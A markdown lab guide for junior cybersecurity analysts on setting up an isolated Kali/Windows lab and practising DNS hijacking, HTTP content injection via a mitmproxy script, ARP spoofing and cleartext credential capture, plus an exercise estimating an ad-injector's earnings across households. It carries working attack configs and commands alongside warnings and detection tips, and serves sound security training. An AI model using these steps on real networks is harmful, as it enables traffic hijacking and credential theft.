# SAFE TESTING LAB SETUP GUIDE
# For Junior Cybersecurity Analysts
====================================

⚠️  CRITICAL: Only test on YOUR OWN equipment in isolated environment
    NEVER test on production networks or others' systems without permission

## 🎯 Purpose

As a cybersecurity analyst, you NEED to understand how these attacks work.
This guide shows you how to set up a SAFE testing environment where you can:

✓ Practice detecting attacks
✓ Understand attack mechanisms
✓ Test security tools
✓ Build your resume/portfolio
✓ Learn without breaking laws

## 🏗️ LAB ARCHITECTURE

```
┌──────────────────────────────────────────────────────────┐
│                    ISOLATED LAB NETWORK                   │
│                   (NOT connected to internet)             │
├──────────────────────────────────────────────────────────┤
│                                                            │
│  ┌─────────────┐      ┌─────────────┐     ┌───────────┐ │
│  │  Test       │      │  Attack     │     │  Victim   │ │
│  │  Router     │──────│  Machine    │─────│  Machine  │ │
│  │             │      │  (Kali)     │     │  (Win10)  │ │
│  └─────────────┘      └─────────────┘     └───────────┘ │
│                                                            │
│  All on same switch/network (isolated from real network)  │
└──────────────────────────────────────────────────────────┘
```

## 🛠️ Lab Setup Options

### OPTION 1: Virtual Lab (Easiest - No extra hardware needed)
**Recommended for beginners**

**What you need:**
- Your current PC (Windows)
- VirtualBox or VMware Player (free)
- 16GB+ RAM recommended
- 100GB+ free disk space

**Virtual Machines to create:**
1. **Attacker VM:** Kali Linux (free)
2. **Victim VM:** Windows 10 (or use Windows 11 trial)
3. **Router VM:** pfSense (free) or use VirtualBox network settings

**Cost:** $0 (all free software)
**Time to setup:** 2-3 hours

### OPTION 2: Physical Lab (More realistic)
**Best learning experience**

**What you need:**
- Old/cheap WiFi router ($20-30 used)
- Old laptop #1 (attacker - install Kali Linux)
- Old laptop #2 (victim - Windows)
- Ethernet switch (optional, $15)

**Cost:** $50-100 if buying used equipment
**Time to setup:** 3-4 hours

### OPTION 3: Cloud Lab (Advanced)
**For testing larger-scale scenarios**

**What you need:**
- AWS/Azure/GCP account (free tier available)
- Multiple VMs in isolated VPC/VNET
- Firewall rules to prevent external access

**Cost:** $10-50/month (can use free tier)
**Time to setup:** 4-6 hours

## 📋 STEP-BY-STEP: Virtual Lab Setup

### Part 1: Install VirtualBox

1. Download VirtualBox:
   https://www.virtualbox.org/wiki/Downloads

2. Install with default settings

3. Download VirtualBox Extension Pack (same page)

### Part 2: Create Attacker VM (Kali Linux)

1. Download Kali Linux VM:
   https://www.kali.org/get-kali/#kali-virtual-machines
   - Choose "VirtualBox" version
   - 64-bit recommended

2. Import to VirtualBox:
   - File → Import Appliance
   - Select downloaded .ova file
   - Adjust RAM: 4GB minimum
   - Import

3. Configure Network:
   - Settings → Network
   - Adapter 1: Internal Network
   - Name: "LabNetwork"

4. Start VM:
   - Default credentials: kali / kali
   - Update: `sudo apt update && sudo apt upgrade -y`

### Part 3: Create Victim VM (Windows)

1. Download Windows 10 VM:
   https://developer.microsoft.com/en-us/windows/downloads/virtual-machines/
   - Choose "VirtualBox" platform
   - Extract the .ova file

2. Import to VirtualBox:
   - File → Import Appliance
   - Select .ova file
   - RAM: 4GB minimum
   - Import

3. Configure Network:
   - Settings → Network
   - Adapter 1: Internal Network
   - Name: "LabNetwork" (SAME as Kali)

4. Start VM:
   - Complete Windows setup
   - Disable Windows Defender (for testing only!)
   - Install Firefox/Chrome

### Part 4: Configure Networking

**On Kali Linux (Attacker):**
```bash
# Set static IP
sudo ip addr add 192.168.100.10/24 dev eth0
sudo ip link set eth0 up

# Verify
ip addr show eth0
```

**On Windows (Victim):**
1. Open Settings → Network & Internet
2. Change adapter options
3. Right-click Ethernet → Properties
4. IPv4 → Properties
5. Use this IP address:
   - IP: 192.168.100.20
   - Subnet: 255.255.255.0
   - Gateway: 192.168.100.1 (we'll simulate)
   - DNS: 192.168.100.10 (points to Kali!)

**Test Connectivity:**
```powershell
# On Windows VM
ping 192.168.100.10
# Should get replies from Kali
```

## 🧪 LAB EXERCISE 1: DNS Hijacking Test

**Objective:** Intercept DNS queries and redirect traffic

### On Kali (Attacker):

```bash
# Install dnsmasq (lightweight DNS server)
sudo apt install dnsmasq

# Create config
sudo nano /etc/dnsmasq.conf
```

Add this configuration:
```
# Listen on eth0
interface=eth0
bind-interfaces

# Don't read /etc/hosts
no-hosts

# Log all queries
log-queries
log-facility=/var/log/dnsmasq.log

# Hijack specific domains
address=/facebook.com/192.168.100.10
address=/youtube.com/192.168.100.10
address=/amazon.com/192.168.100.10

# Forward other queries to real DNS
server=8.8.8.8
```

Start DNS server:
```bash
# Stop system DNS (if running)
sudo systemctl stop systemd-resolved

# Start dnsmasq
sudo systemctl start dnsmasq

# Check status
sudo systemctl status dnsmasq

# Watch logs in real-time
sudo tail -f /var/log/dnsmasq.log
```

### On Windows (Victim):

```powershell
# Test DNS resolution
nslookup facebook.com 192.168.100.10

# Should return 192.168.100.10 (hijacked!)
```

**Expected Result:**
- DNS queries to facebook.com return attacker's IP
- Victim thinks facebook.com is at 192.168.100.10
- In real attack, attacker would run proxy at that IP

**What you learned:**
✓ How DNS hijacking works
✓ How to detect it (compare DNS results)
✓ Why HTTPS is important (can't inject if encrypted)

## 🧪 LAB EXERCISE 2: HTTP Injection Test

**Objective:** Inject content into HTTP traffic

### On Kali (Attacker):

```bash
# Install mitmproxy
sudo apt install mitmproxy

# Create injection script
nano ~/inject-test.py
```

Simple injection script:
```python
from mitmproxy import http

def response(flow: http.HTTPFlow):
    if "text/html" in flow.response.headers.get("content-type", ""):
        html = flow.response.get_text()
        
        # Inject test banner
        injection = '''
        <div style="position:fixed;top:0;width:100%;background:red;color:white;
                    padding:10px;text-align:center;z-index:9999;">
            ⚠️ INJECTED BY LAB ATTACKER - This proves injection works!
        </div>
        '''
        
        modified = html.replace('<body>', '<body>' + injection)
        flow.response.set_text(modified)
        print(f"[INJECTED] {flow.request.url}")

addons = [response]
```

Run proxy:
```bash
# Enable IP forwarding
sudo sysctl -w net.ipv4.ip_forward=1

# Run transparent proxy
mitmdump -s ~/inject-test.py --mode transparent --listen-port 8080

# In another terminal, set up iptables redirect
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 \
     -j REDIRECT --to-port 8080
```

### On Windows (Victim):

```powershell
# Visit HTTP (not HTTPS!) sites
# Try: http://example.com
# Try: http://neverssl.com

# You should see the red banner at the top!
```

**Expected Result:**
- Red warning banner appears on HTTP sites
- HTTPS sites (https://) are NOT affected (encrypted!)
- You can see injection happening in real-time

**What you learned:**
✓ How HTTP injection works
✓ Why HTTPS prevents injection
✓ How to detect injected content
✓ Real-world attack simulation

## 🧪 LAB EXERCISE 3: ARP Spoofing Test

**Objective:** Perform Man-in-the-Middle attack

### On Kali (Attacker):

```bash
# Install tools
sudo apt install dsniff arpspoof

# Enable IP forwarding
sudo sysctl -w net.ipv4.ip_forward=1

# Start ARP spoofing
# Tell victim (192.168.100.20) that we are the gateway (192.168.100.1)
sudo arpspoof -i eth0 -t 192.168.100.20 192.168.100.1

# In another terminal, run reverse spoof
sudo arpspoof -i eth0 -t 192.168.100.1 192.168.100.20
```

### On Windows (Victim):

```powershell
# Check ARP table BEFORE attack
arp -a

# After attack starts, check again
arp -a

# You'll see gateway MAC changed to attacker's MAC!
```

**Detection Methods to Test:**
```powershell
# Method 1: Check for duplicate MACs
arp -a | findstr "dynamic"

# Method 2: Monitor ARP changes
# Install arp-watch tool and monitor alerts
```

**Expected Result:**
- All traffic flows through attacker
- Attacker can see everything
- Attacker can modify HTTP traffic
- HTTPS traffic is encrypted (can't see content)

**What you learned:**
✓ How ARP spoofing works
✓ How to detect duplicate MAC addresses
✓ Importance of HTTPS and VPN
✓ Why physical network security matters

## 🧪 LAB EXERCISE 4: Data Collection Test

**Objective:** See what data attacker can collect

### On Kali (Attacker):

```bash
# Install Wireshark
sudo apt install wireshark

# Run as root
sudo wireshark
```

Wireshark filters to try:
```
# See all HTTP traffic
http

# See DNS queries
dns

# See all traffic from victim
ip.src == 192.168.100.20

# See passwords in clear text (HTTP form posts)
http.request.method == "POST"
```

### On Windows (Victim):

```
# Visit HTTP sites (not HTTPS!)
# Try to login to: http://testphp.vulnweb.com/
# Search for something on HTTP site
# Fill out a form
```

**What you'll see in Wireshark:**
- Every website visited (DNS queries)
- Form data submitted
- Passwords in clear text (if HTTP!)
- Search queries
- All browsing history

**Expected Result:**
- Clear demonstration of why HTTPS is critical
- Understand what attackers can see
- Motivation to always use encrypted connections

**What you learned:**
✓ What data flows in clear text
✓ How packet capture works
✓ Why HTTPS encrypts everything
✓ Value of VPN for privacy

## 📊 Lab Exercise 5: Earnings Simulation

**Objective:** Calculate how much attacker could earn

Create a spreadsheet tracking:

```
Date: [Today]
Test Duration: 1 hour
HTTP Pages Loaded: [count them]
Ads that COULD be injected: [pages × 2]

Revenue Calculations:
- Ad impressions: [ads] × $0.003 = $[amount]
- If pop-ups (10%): [ads × 0.1] × $0.005 = $[amount]
- Extrapolate to 24 hours: $[amount] × 24
- Extrapolate to 30 days: $[amount] × 30
- Extrapolate to 30 households: $[amount] × 30

Annual Earnings Estimate: $[amount] × 12
```

**Expected Result:**
- Concrete understanding of financial motive
- Proof that this is profitable
- Evidence for reporting

## 🎓 Learning Outcomes

After completing this lab, you will:

✓ Understand how DNS hijacking works
✓ Know how to detect MitM attacks
✓ See HTTP injection in action
✓ Understand why HTTPS is critical
✓ Know how to collect evidence
✓ Be able to explain attacks to others
✓ Have portfolio project for resume
✓ Be better cybersecurity analyst

## 📝 Documentation Tips

**For Your Portfolio:**

1. **Take Screenshots:**
   - Wireshark captures
   - Injected content
   - ARP spoofing detection
   - DNS hijacking evidence

2. **Write Report:**
   - Lab setup
   - Each exercise
   - Results
   - Lessons learned
   - Detection methods
   - Mitigation strategies

3. **Create Presentation:**
   - Show employers/interviewers
   - Demonstrate practical knowledge
   - Explain countermeasures
   - Discuss real-world implications

4. **GitHub Repository:**
   - Upload lab scripts
   - Document setup process
   - Share detection tools
   - Include write-ups

**Sample Portfolio Title:**
"Network Traffic Injection: Attack Simulation and Detection Lab"

## ⚠️ SAFETY & LEGAL REMINDERS

### DO:
✓ Test ONLY on your own isolated lab
✓ Document everything for learning
✓ Understand the "why" behind each attack
✓ Practice detection methods
✓ Learn ethical hacking principles
✓ Build security career skills

### DON'T:
✗ Test on production networks
✗ Test on others' equipment without permission
✗ Connect lab to real internet while attacking
✗ Use techniques for malicious purposes
✗ Test at work without authorization
✗ Assume "just testing" is legal defense

### Legal Note:
Even in a lab, if you:
- Connect to internet while running attacks
- Accidentally affect others' traffic
- Test on shared networks

You could be liable. Always isolate your lab!

## 📚 Next Steps

### After Lab Completion:

1. **Get Certified:**
   - CEH (Certified Ethical Hacker)
   - OSCP (Offensive Security)
   - Security+ (CompTIA)

2. **Join Communities:**
   - HackTheBox
   - TryHackMe
   - DEFCON groups
   - Local security meetups

3. **Practice More:**
   - Set up more complex labs
   - Try other attack types
   - Build detection systems
   - Create countermeasures

4. **Give Back:**
   - Teach others
   - Write blog posts
   - Create tutorials
   - Help secure your community

## 🎯 Lab Checklist

Before starting:
- ☐ VirtualBox installed
- ☐ Kali Linux VM created
- ☐ Windows VM created
- ☐ Network configured (isolated!)
- ☐ Both VMs can ping each other
- ☐ Not connected to real network
- ☐ Documentation ready

During lab:
- ☐ Take screenshots
- ☐ Write notes
- ☐ Test each exercise
- ☐ Try detection methods
- ☐ Understand results
- ☐ Calculate financial impact

After lab:
- ☐ Shut down VMs
- ☐ Write report
- ☐ Create presentation
- ☐ Upload to portfolio
- ☐ Share learnings (ethically!)

## 💡 Pro Tips

1. **Snapshot VMs:**
   - Take snapshot before each test
   - Restore if something breaks
   - Save different attack scenarios

2. **Use Dedicated Host:**
   - Old laptop just for lab
   - No personal data on it
   - Can leave VMs running

3. **Document Everything:**
   - Every command
   - Every result
   - Every failure
   - Builds knowledge base

4. **Time Your Tests:**
   - How long to setup attack?
   - How long to detect?
   - How long to mitigate?
   - Real-world timing matters

5. **Test Countermeasures:**
   - Try ad blockers
   - Try VPN
   - Try DNS over HTTPS
   - See what works!

## 🚀 You're Ready!

You now have everything you need to:
- Set up safe testing environment
- Practice real attack techniques
- Understand detection methods
- Build cybersecurity skills
- Create portfolio projects
- Advance your career

Remember: With great power comes great responsibility.
Use this knowledge to PROTECT, not to harm.

Good luck, future security expert! 🔒

---

**Questions?** Common resources:
- r/AskNetsec (Reddit)
- Cybersecurity Stack Exchange
- SANS Reading Room
- OWASP Foundation
- Your local hacker space

**Want more labs?**
- VulnHub (free vulnerable VMs)
- Metasploitable (deliberately vulnerable)
- DVWA (Damn Vulnerable Web App)
- WebGoat (OWASP training)
